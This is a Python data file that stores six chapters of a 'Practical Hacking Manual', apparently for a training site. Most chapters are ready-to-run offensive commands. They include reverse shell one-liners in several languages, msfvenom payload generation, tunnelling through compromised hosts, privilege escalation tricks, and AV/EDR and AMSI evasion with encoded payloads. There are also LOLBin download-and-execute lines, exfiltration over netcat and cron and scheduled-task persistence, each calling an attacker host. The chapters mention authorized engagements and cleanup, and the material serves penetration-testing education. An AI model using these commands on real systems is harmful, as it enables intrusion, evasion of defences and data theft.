"""The Practical Hacking Manual — hands-on offensive techniques. Category: "Hacking"."""

HACKING_MANUAL = [
    {
        "slug": "hkm-01-mindset-workflow",
        "category": "Hacking",
        "title": "Hacking Manual Ch.1 — The Hacker Mindset & Workflow",
        "summary": "How attackers think, the repeatable workflow, and note-taking that wins engagements.",
        "body": """**The mindset**
Hacking is systematic curiosity: assume everything is misconfigured until proven otherwise, enumerate relentlessly, and chain small weaknesses into big impact. Attackers win by **thoroughness**, not magic.

**The repeatable workflow**
1. **Enumerate** — the more you find, the more you can attack. 80% of your time.
2. **Foothold** — one working entry (weak cred, exposed service, web bug).
3. **Escalate** — local privilege escalation to root/SYSTEM.
4. **Pivot** — reach new networks from the compromised host.
5. **Loot & report** — prove impact, document everything.

**Enumerate, then enumerate again**
Every new credential, file, or host opens new enumeration. When stuck, go back and enumerate what you skipped: other ports, other vhosts, config files, comments in HTML/JS.

**Note-taking (the pro habit)**
Keep a live log per target:
```
## 10.10.10.5
- 22 ssh OpenSSH 8.2
- 80 http Apache 2.4.49  <-- CVE-2021-41773 path traversal
- creds: svc:Summer2026!  (from config.php)
- foothold: webshell via upload -> www-data
- privesc: sudo tar -> root
```
Use Markdown + screenshots. Your notes become the report (Ethical Hacking Manual Ch.12).

**Command logging**
```
script -a ~/eng/target/terminal.log     # record everything you type
```

**When you're stuck (the checklist)**
- Did I scan all 65535 TCP ports? UDP top ports?
- Did I check every vhost and every directory?
- Did I read every config, backup, and comment?
- Did I try default/weak creds on every service?
- Did I run linpeas/winpeas and actually read it?
- Did I search exploit-db for every version?""",
    },
    {
        "slug": "hkm-02-shells-payloads",
        "category": "Hacking",
        "title": "Hacking Manual Ch.2 — Shells, Payloads & Listeners",
        "summary": "Bind vs reverse shells, one-liners for every language, and upgrading to a full TTY.",
        "body": """**Bind vs reverse shells**
- **Reverse:** target connects back to you (beats inbound firewalls). Default choice.
- **Bind:** target listens, you connect in (needs an open inbound port).

**Start a listener first**
```
nc -lvnp 4444                 # simple
rlwrap nc -lvnp 4444          # with history/arrow keys
# metasploit handler (robust)
msfconsole -q -x "use multi/handler; set payload linux/x64/shell_reverse_tcp; set LHOST 10.0.0.5; set LPORT 4444; run"
```

**Reverse shell one-liners (run on target)**
```
# Bash
bash -i >& /dev/tcp/10.0.0.5/4444 0>&1
# Python
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("10.0.0.5",4444));[os.dup2(s.fileno(),f) for f in(0,1,2)];subprocess.call(["/bin/bash","-i"])'
# PHP
php -r '$s=fsockopen("10.0.0.5",4444);exec("/bin/sh -i <&3 >&3 2>&3");'
# Perl
perl -e 'use Socket;$i="10.0.0.5";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");'
# Netcat (no -e)
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.0.0.5 4444 >/tmp/f
# PowerShell (Windows)
powershell -nop -c "$c=New-Object Net.Sockets.TCPClient('10.0.0.5',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$s.Write(([Text.Encoding]::ASCII).GetBytes($r),0,$r.Length)}"
```

**Generate payloads with msfvenom**
```
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.0.0.5 LPORT=4444 -f exe -o s.exe
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=10.0.0.5 LPORT=4444 -f elf -o s.elf
```

**Upgrade a dumb shell to a full TTY**
```
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl-Z
stty raw -echo; fg
export TERM=xterm
```
This gives tab-completion, arrows, Ctrl-C and clear.""",
    },
    {
        "slug": "hkm-03-tunneling-pivoting",
        "category": "Hacking",
        "title": "Hacking Manual Ch.3 — Tunneling, Pivoting & Port Forwarding",
        "summary": "Reach internal networks through a foothold using SSH, chisel, ligolo and proxychains.",
        "body": """**The goal:** from one compromised host, reach machines you cannot touch directly.

**SSH port forwarding**
```
ssh -L 8080:127.0.0.1:80 user@pivot      # local: your:8080 -> pivot's localhost:80
ssh -R 4444:127.0.0.1:4444 user@pivot    # remote: pivot:4444 -> your:4444
ssh -D 1080 user@pivot                   # dynamic SOCKS proxy on :1080
```

**proxychains (route any tool through a SOCKS proxy)**
```
# /etc/proxychains4.conf -> socks5 127.0.0.1 1080
proxychains nmap -sT -Pn 172.16.0.5
proxychains curl http://172.16.0.5
```
Use `-sT` with nmap through proxychains (connect scan only).

**chisel (when there's no SSH)**
```
# attacker
./chisel server -p 8000 --reverse
# victim
./chisel client 10.0.0.5:8000 R:socks       # reverse SOCKS back to you
./chisel client 10.0.0.5:8000 R:8080:172.16.0.5:80   # forward one internal port
```

**ligolo-ng (clean TUN-based pivoting)**
```
# attacker
sudo ip tuntap add user $USER mode tun ligolo && sudo ip link set ligolo up
./proxy -selfcert
# victim
./agent -connect 10.0.0.5:11601
# in proxy: session -> start, then add a route to the internal subnet
sudo ip route add 172.16.0.0/24 dev ligolo
```
Now your box talks to `172.16.0.0/24` as if plugged in.

**Double pivot**
Chain proxies: foothold A reaches subnet B; from a host in B you set up a second tunnel to reach subnet C. Document each hop.

**Forwarding a single service quickly**
```
socat TCP-LISTEN:8080,fork TCP:172.16.0.5:80    # on the pivot
```""",
    },
    {
        "slug": "hkm-04-privesc-cheatsheets",
        "category": "Hacking",
        "title": "Hacking Manual Ch.4 — Privilege Escalation Cheatsheets",
        "summary": "Fast Linux and Windows local-privesc checks and the classic escalation paths.",
        "body": """**Linux — enumerate first**
```
id; sudo -n -l; uname -a
find / -perm -4000 -type f 2>/dev/null     # SUID
getcap -r / 2>/dev/null                     # capabilities
cat /etc/crontab; ls -la /etc/cron.*        # cron
./linpeas.sh | tee linpeas.txt              # automated
./pspy64                                     # watch root cron live
```

**Linux — classic paths**
- **sudo entry** → GTFOBins escape: `sudo less /etc/profile` → `!sh`; `sudo vim -c ':!/bin/sh'`.
- **SUID binary** → GTFOBins, e.g. `find . -exec /bin/sh -p \\; -quit`.
- **Capability** `cap_setuid` on python → `python3 -c 'import os;os.setuid(0);os.system("/bin/sh")'`.
- **Writable /etc/passwd** → add a root user with a known hash.
- **Writable cron script run by root** → append a reverse shell / `chmod +s /bin/bash`.
- **Kernel exploit** (last resort) → match `uname -r` to a CVE (DirtyPipe, PwnKit, etc.).

**PwnKit (CVE-2021-4034) one-liner check**
```
ls -l $(which pkexec)     # SUID pkexec present on many distros = likely vulnerable
```

**Windows — enumerate first**
```
whoami /priv              # look for SeImpersonate/SeBackup/SeRestore
systeminfo                # patch level
.\\winPEASx64.exe
cmdkey /list              # stored credentials
```

**Windows — classic paths**
- **SeImpersonatePrivilege** → Potato family (PrintSpoofer/GodPotato) → SYSTEM.
- **Unquoted service path** with a writable folder → plant a binary.
- **Weak service permissions** → `sc config <svc> binpath= "C:\\evil.exe"`.
- **AlwaysInstallElevated** (both HKLM+HKCU set) → malicious MSI runs as SYSTEM.
- **Stored creds** → `cmdkey`, unattend.xml, registry autologon.

**PrintSpoofer (SeImpersonate → SYSTEM)**
```
PrintSpoofer64.exe -i -c cmd
```

**GTFOBins / LOLBAS** are your reference bibles for abusing legit binaries.""",
    },
    {
        "slug": "hkm-05-evasion-basics",
        "category": "Hacking",
        "title": "Hacking Manual Ch.5 — AV/EDR Evasion Basics",
        "summary": "Why payloads get caught and the fundamental techniques to reduce detection (authorized use).",
        "body": """**Context:** evasion is for authorized red-team work that also tests the blue team. Never deploy malware outside an engagement.

**Why payloads get caught**
- **Signatures:** known byte patterns (e.g. default msfvenom shellcode).
- **Heuristics/behavior:** suspicious API call sequences, injection, LSASS access.
- **AMSI:** Windows scans scripts (PowerShell/VBA) before execution.
- **EDR hooks:** userland hooks on common APIs record behavior.

**Reducing static detection**
- Avoid default templates; generate unique payloads.
- **Encode/encrypt** the payload; decrypt at runtime.
```
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=10.0.0.5 LPORT=443 -e x64/xor_dynamic -f raw -o p.bin
```
- Compile your own loader (C/C#/Nim/Go) rather than dropping known binaries.

**AMSI (PowerShell) fundamentals**
- AMSI scans script content; obfuscation and in-memory patching are common bypasses (version-specific).
- Prefer `reverse_https` on 443 to blend with normal traffic.

**Living off the land (LOLBins/LOLBAS)**
Use trusted, signed system binaries so nothing new is dropped:
```
certutil -urlcache -f http://10.0.0.5/x.exe x.exe   # download
regsvr32 /s /u /i:http://10.0.0.5/x.sct scrobj.dll  # execute
rundll32, mshta, wmic, bitsadmin ...                 # classic LOLBins
```

**Behavioral stealth**
- Avoid touching LSASS directly; use indirect credential techniques.
- Sleep/jitter your C2 beacons; avoid bursty traffic.
- Minimize process injection; prefer legitimate-looking parent/child chains.

**Reporting value**
Document what evaded detection and what got caught — that gap is exactly what the blue team needs to improve (detections, logging, EDR tuning).""",
    },
    {
        "slug": "hkm-06-exfil-cleanup",
        "category": "Hacking",
        "title": "Hacking Manual Ch.6 — Exfiltration, Persistence & Cleanup",
        "summary": "Proving impact responsibly, persistence options, and leaving the environment clean.",
        "body": """**Prove impact without causing harm**
You rarely need to steal real data to prove a breach — a redacted screenshot, a file count, or a hash is enough. Follow the RoE: many engagements forbid exfiltrating production/customer data.

**Data transfer channels (authorized)**
```
# HTTP pull
python3 -m http.server 8000        # attacker
wget http://10.0.0.5:8000/tool     # victim
# push over nc
nc -lvnp 4444 > loot.tgz           # attacker receives
tar czf - /data | nc 10.0.0.5 4444 # victim sends
# over SSH
scp file user@10.0.0.5:/loot/
# DNS/ICMP covert channels exist but are usually out of scope
```

**Staging & compression**
```
tar czf /tmp/.cache.tgz /path/to/data
# split large files to avoid detection/size limits
split -b 5M /tmp/.cache.tgz part_
```

**Persistence (only if RoE allows — always documented)**
- **Linux:** SSH key in `~/.ssh/authorized_keys`, a cron/systemd timer, a new low-profile user.
```
echo "ssh-ed25519 AAAA... attacker" >> ~/.ssh/authorized_keys
(crontab -l; echo "*/10 * * * * /tmp/.beacon.sh") | crontab -
```
- **Windows:** scheduled task, Run key, new service, or a startup shortcut.
```
schtasks /create /tn Updater /tr C:\\temp\\b.exe /sc minute /mo 10 /ru SYSTEM
```
Record **every** persistence artifact so you can remove it.

**Cleanup checklist (leave it as you found it)**
- Remove uploaded tools, payloads, webshells.
- Remove persistence (keys, tasks, users, services) you created.
- Restore any modified configs/permissions.
- Note anything that could not be cleaned so the client can.

**Log awareness**
Understand that your actions are logged (auth.log, Windows Event Log, EDR). Clearing logs is itself detectable and usually out of scope — the goal of an ethical test is to be found, measured, and to improve defenses.

**Final step → the report**
Hand everything to Ethical Hacking Manual Ch.12: findings, evidence, attack path, severity and remediation. The clean environment + clear report is the professional deliverable.""",
    },
]
